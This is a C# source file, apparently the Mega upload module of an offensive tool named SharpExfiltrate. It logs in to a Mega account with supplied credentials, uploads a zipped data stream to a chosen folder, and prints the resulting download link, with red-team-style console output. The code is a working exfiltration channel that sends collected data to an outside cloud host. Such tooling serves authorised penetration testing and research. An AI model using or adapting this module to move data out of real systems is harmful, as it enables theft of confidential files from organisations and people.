using CG.Web.MegaApiClient;
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using SharpExfiltrate.Models;
namespace SharpExfiltrate.Modules
{


    public class Mega
    {

        public Mega(MegaOptions megaOptions)
        {
            this.megaOptions = megaOptions;
        }

        public MegaOptions megaOptions { get; set; }

        public async Task<int> UploadFile(Stream zipStream, string newFileName)
        {
            Console.WriteLine("[+] Launching Mega module");

            var client = new MegaApiClient();

            try
            {
                Console.WriteLine("[+] Performing Mega authentication");

                await client.LoginAsync(
                    megaOptions.Email,
                    megaOptions.Password
                );

                Console.WriteLine("[+] Authentication successful");

                var nodes = await client.GetNodesAsync();

                INode parentNode;

                if (!string.IsNullOrWhiteSpace(megaOptions.FolderName))
                {
                    parentNode = nodes.FirstOrDefault(x =>
                        x.Type == NodeType.Directory &&
                        x.Name.Equals(megaOptions.FolderName, StringComparison.OrdinalIgnoreCase)
                    );

                    if (parentNode == null)
                    {
                        Console.WriteLine($"[!] Mega folder not found: {megaOptions.FolderName}");
                        return 0;
                    }
                }
                else
                {
                    parentNode = nodes.First(x => x.Type == NodeType.Root);
                }

                if (zipStream.CanSeek)
                    zipStream.Position = 0;

                long totalSize = zipStream.CanSeek ? zipStream.Length : 0;

                var progress = new Progress<double>(percent =>
                {
                    Console.WriteLine(
                        $"[+] Uploading {newFileName} {BytesToString(totalSize)} - ({percent:0.00}%)"
                    );
                });

                Console.WriteLine("[+] Starting Mega upload");

                var uploadedNode = await client.UploadAsync(
                    zipStream,
                    newFileName,
                    parentNode,
                    progress
                );

                var downloadLink = await client.GetDownloadLinkAsync(uploadedNode);

                Console.WriteLine($"[+] Upload completed, file located: {downloadLink}");

                return 0;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[!] Mega upload failed: {ex.Message}");
                return 1;
            }
            finally
            {
                if (client.IsLoggedIn)
                    await client.LogoutAsync();
            }
        }

        private static string BytesToString(long byteCount)
        {
            string[] suf = { "B", "KB", "MB", "GB", "TB" };

            if (byteCount == 0)
                return "0 B";

            long bytes = Math.Abs(byteCount);
            int place = Convert.ToInt32(Math.Floor(Math.Log(bytes, 1024)));
            double num = Math.Round(bytes / Math.Pow(1024, place), 2);

            return $"{Math.Sign(byteCount) * num} {suf[place]}";
        }
    }
}
